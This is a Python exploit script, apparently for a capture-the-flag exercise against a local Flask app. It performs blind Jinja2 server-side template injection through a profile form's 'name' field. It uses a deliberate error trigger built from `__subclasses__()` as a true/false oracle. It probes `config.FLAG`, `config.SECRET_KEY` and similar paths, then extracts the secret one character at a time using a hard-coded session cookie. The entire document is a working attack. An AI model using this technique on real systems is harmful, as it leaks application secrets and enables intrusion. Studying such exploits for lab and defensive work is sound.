import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

def get_status(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code
    except Exception as e:
        print(f"[!] Error: {e}")
        return None

# Step 1: Verify baseline primitives WITHOUT else branch
print("[*] Step 1: Verifying baseline primitives (no else branch)...")

# True condition with safe output -> should be 302
s1 = get_status("{% if 1==1 %}{{1}}{% endif %}")
print(f"  {{% if 1==1 %}}{{{{1}}}}{{% endif %}} -> {s1}")

# True condition with TRIGGER -> should be 500
s2 = get_status("{% if 1==1 %}" + TRIGGER + "{% endif %}")
print(f"  {{% if 1==1 %}}TRIGGER{{% endif %}} -> {s2}")

# False condition with TRIGGER -> should be 302 (lazy eval skips TRIGGER)
s3 = get_status("{% if 1==2 %}" + TRIGGER + "{% endif %}")
print(f"  {{% if 1==2 %}}TRIGGER{{% endif %}} -> {s3}")

if s1 != 302 or s2 != 500 or s3 != 302:
    print("[-] Baseline primitive broken!")
    sys.exit(1)
print("[+] Baseline OK: true+safe=302, true+trigger=500, false+trigger=302")

# Step 2: Check config.FLAG existence using TWO SEPARATE REQUESTS (no else)
print("\n[*] Step 2: Checking config.FLAG existence (two separate requests)...")

# Request A: {% if config.FLAG %}{{1}}{% endif %} -> 302 means truthy, 500 means error
sA = get_status("{% if config.FLAG %}{{1}}{% endif %}")
print(f"  {{% if config.FLAG %}}{{{{1}}}}{{% endif %}} -> {sA}")

# Request B: {% if config.FLAG %}TRIGGER{% endif %} -> 500 means truthy, 302 means falsy
sB = get_status("{% if config.FLAG %}" + TRIGGER + "{% endif %}")
print(f"  {{% if config.FLAG %}}TRIGGER{{% endif %}} -> {sB}")

# Determine truthiness
if sA == 302 and sB == 500:
    print("[+] config.FLAG is TRUTHY (302 for safe, 500 for trigger)")
    FLAG_PATH = "config.FLAG"
elif sA == 500 and sB == 500:
    print("[!] config.FLAG causes error even with safe output - might be restricted access")
    # Try alternative paths
    FLAG_PATH = None
    for alt in ["request.application.config.FLAG", "config.SECRET_KEY", "config.flag"]:
        sA2 = get_status("{% if " + alt + " %}{{1}}{% endif %}")
        sB2 = get_status("{% if " + alt + " %}" + TRIGGER + "{% endif %}")
        print(f"  {alt}: safe={sA2}, trigger={sB2}")
        if sA2 == 302 and sB2 == 500:
            print(f"[+] {alt} is TRUTHY")
            FLAG_PATH = alt
            break
else:
    print(f"[?] Unexpected: safe={sA}, trigger={sB}")
    FLAG_PATH = None

if not FLAG_PATH:
    print("[-] No truthy flag path found")
    sys.exit(1)

print(f"\n[*] Using path: {FLAG_PATH}")

# Step 3: Extract using CORRECT primitive
# For char matching: {% if FLAG[pos]=='c' %}TRIGGER{% endif %}
#   Match (true) -> TRIGGER executes -> 500
#   No match (false) -> TRIGGER skipped -> 302
# So: 500 = MATCH, 302 = NO MATCH
print("\n[*] Step 3: Extracting flag (500=match, 302=no match)...")
extracted = ""
charset = string.printable.strip()
MAX_LEN = 200

for pos in range(MAX_LEN):
    found_char = False
    for c in charset:
        if c in ("'", '"', '\\', '{', '}', '%'):
            continue
        
        p = "{% if " + FLAG_PATH + "[" + str(pos) + "] == '" + c + "' %}" + TRIGGER + "{% endif %}"
        s = get_status(p)
        
        if s == 500:
            extracted += c
            print(f"  [{pos}] = '{c}' -> {extracted}")
            found_char = True
            break
        elif s != 302:
            print(f"  [{pos}] Unexpected status {s} for char '{c}'")
    
    if not found_char:
        # Try special chars with double-quote wrapping
        for c in ("'", '"', '\\', '{', '}', '%'):
            if c == "'":
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "\'" %}' + TRIGGER + '{% endif %}'
            elif c == '"':
                p = "{% if " + FLAG_PATH + "[" + str(pos) + "] == '\"' %}" + TRIGGER + "{% endif %}"
            elif c == '\\':
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "\\\\" %}' + TRIGGER + '{% endif %}'
            else:
                p = '{% if ' + FLAG_PATH + '[' + str(pos) + '] == "' + c + '" %}' + TRIGGER + '{% endif %}'
            
            s = get_status(p)
            if s == 500:
                extracted += c
                print(f"  [{pos}] = '{c}' (special) -> {extracted}")
                found_char = True
                break
        
        if not found_char:
            print(f"  [{pos}] No match -> end of string")
            break

print(f"\n[+] EXTRACTED: {extracted}")
print(f"[+] Length: {len(extracted)}")

# Verify full string
if len(extracted) > 3:
    safe = extracted.replace("'", "\\'").replace("\\", "\\\\")
    vp = "{% if " + FLAG_PATH + " == '" + safe + "' %}" + TRIGGER + "{% endif %}"
    sv = get_status(vp)
    if sv == 500:
        print("[+] Full string verification PASSED")
    else:
        print(f"[-] Full string verification FAILED (status={sv})")

print("\n[*] Done")
